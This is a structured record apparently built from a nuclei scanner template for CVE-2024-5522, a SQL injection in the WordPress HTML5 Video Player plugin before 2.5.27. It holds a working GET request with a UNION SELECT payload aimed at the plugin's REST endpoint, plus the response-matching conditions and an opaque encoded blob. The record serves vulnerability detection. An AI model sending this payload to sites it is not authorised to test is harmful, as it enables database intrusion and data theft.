# Slot: ca9171bbc8eca48e
## Domain
security/nuclei/critical

## Invariant
WordPress HTML5 Video Player < 2.5.27 - SQL Injection

## Context
tags: wpscan, cve, cve2024, wordpress, wp-plugin, wp, sqli, html5-video-player, vuln, vkev
cwe: CWE-89
provenance: nuclei-templates/http/cves/2024/CVE-2024-5522.yaml

## Actions
- mimic:http_request method=GET paths=["{{BaseURL}}/wp-json/h5vp/v1/video/0?id='+union all select concat(0x64617461626173653a,1,0x7c76657273696f6e3a,2,0x7c757365723a,md5({{num}})),2,3,4,5,6,7,8-- -"]

## Gate
- word part=body values=['{{md5(num)}}'] cond=or
- status part=body values=[200] cond=or

## Embedding
+Nn66Q/2CQL2/w/7CBDx+wH1+/sKAAfm4/789vrJ+Of/+QXp8v7sD/0D8v8Q7xECDQT/8QcaA+kVEvkXAxDTFvck/e78Ae4FCBwG/wL9AP7/Bf/0Bvn8CRgE7ucG8fL6FvLuf+v69vAKDfPrCf8D9BTz8vn9EgMFCO4RCQ8FExUOGgAB/A0G9wP8HOzp+wH57SXtDvz89hnnH90VEgrtAPj1+SIC6O8M/fn6Av7z8v/1Egn//Aj1EvgB9QYhD/jv5vMKB/z/F+Ul+fcS9P756wbt/RT7APkN4hoPHOoSBI/67QXo9gD2/xMGEe7mEP0V4vQJ9ukL6hUBLRYJ6xcX/OMFDAEQ+gP3AAfbFgP+/wsIDgP9Fhbw+QX2BhbqBe8DAx3qMgDpKQcEFAb69wYD9hEFAwgA/QMUAQDr4+cD8Z/6Hg72+Qni7+7vDPoPBAQG9g8K/vw1Ff77CRUTCuT3HgEFDQb//wftEvYC/PYS/AUOEwoM+wsRB/L/AvzwBBrz

## Metadata
- source: marked
- severity: critical
